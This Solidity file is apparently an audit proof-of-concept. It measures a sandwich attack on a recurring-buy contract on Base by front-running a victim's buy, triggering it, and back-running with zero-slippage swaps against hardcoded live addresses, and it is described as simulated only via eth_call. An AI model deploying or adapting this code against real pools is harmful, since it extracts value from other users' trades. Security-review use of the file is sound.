// SPDX-License-Identifier: MIT
pragma solidity 0.8.28;

import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import {PoolKey, IIndexHook, IPermit2, IUniversalRouter} from "../RecurringBuy.sol";

interface IRecurringBuyPlan {
    function buyPlan(uint256 id, uint256 minShares) external returns (uint256);
}

/// @notice Measures the sandwich a permissionless caller can run around a recurring buy (QuillShield review, finding 1).
/// Never deployed: scripts/recurring-sandwich.ts places its code at a spare address with a state override and runs
/// `run` with eth_call against live Base state. In one call it buys `pushUsdc` of the index (the front-run), triggers
/// the victim's buy, then sells every index token it bought back to USDC (the back-run).
contract SandwichProbe {
    address constant USDC = 0x833589fCD6eDb6E08f4c7C32D4f71b54bdA02913;
    IIndexHook constant HOOK = IIndexHook(0x2Fd0ba044Faa96A9d1B0f010C0Dac3F696aA2888);
    IPermit2 constant PERMIT2 = IPermit2(0x000000000022D473030F116dDEE9F6B43aC78BA3);
    IUniversalRouter constant ROUTER = IUniversalRouter(0x6fF5693b99212Da76ad316178A184AB56D299b43);

    struct ExactInputSingleParams {
        PoolKey poolKey;
        bool zeroForOne;
        uint128 amountIn;
        uint128 amountOutMinimum;
        bytes hookData;
    }

    /// @return victimShares what the victim's buy delivered
    /// @return pushShares index tokens the front-run bought
    /// @return usdcBack USDC the back-run returned (compare with `pushUsdc`)
    function run(address rb, uint256 planId, address index, uint256 pushUsdc)
        external
        returns (uint256 victimShares, uint256 pushShares, uint256 usdcBack)
    {
        (PoolKey memory key,) = HOOK.poolsOf(index);
        if (pushUsdc > 0) pushShares = _swap(key, USDC, index, pushUsdc);
        victimShares = IRecurringBuyPlan(rb).buyPlan(planId, 0);
        if (pushShares > 0) usdcBack = _swap(key, index, USDC, pushShares);
    }

    function _swap(PoolKey memory key, address tokenIn, address tokenOut, uint256 amountIn) internal returns (uint256 out) {
        IERC20(tokenIn).approve(address(PERMIT2), amountIn);
        PERMIT2.approve(tokenIn, address(ROUTER), uint160(amountIn), uint48(block.timestamp));
        bytes[] memory params = new bytes[](3);
        params[0] = abi.encode(tokenIn, amountIn, true);
        params[1] = abi.encode(
            ExactInputSingleParams({
                poolKey: key,
                zeroForOne: key.currency0 == tokenIn,
                amountIn: uint128(amountIn),
                amountOutMinimum: 0,
                hookData: ""
            })
        );
        params[2] = abi.encode(tokenOut, uint256(0));
        bytes[] memory inputs = new bytes[](1);
        inputs[0] = abi.encode(hex"0b060f", params);
        uint256 before = IERC20(tokenOut).balanceOf(address(this));
        ROUTER.execute(hex"10", inputs, block.timestamp);
        out = IERC20(tokenOut).balanceOf(address(this)) - before;
    }
}
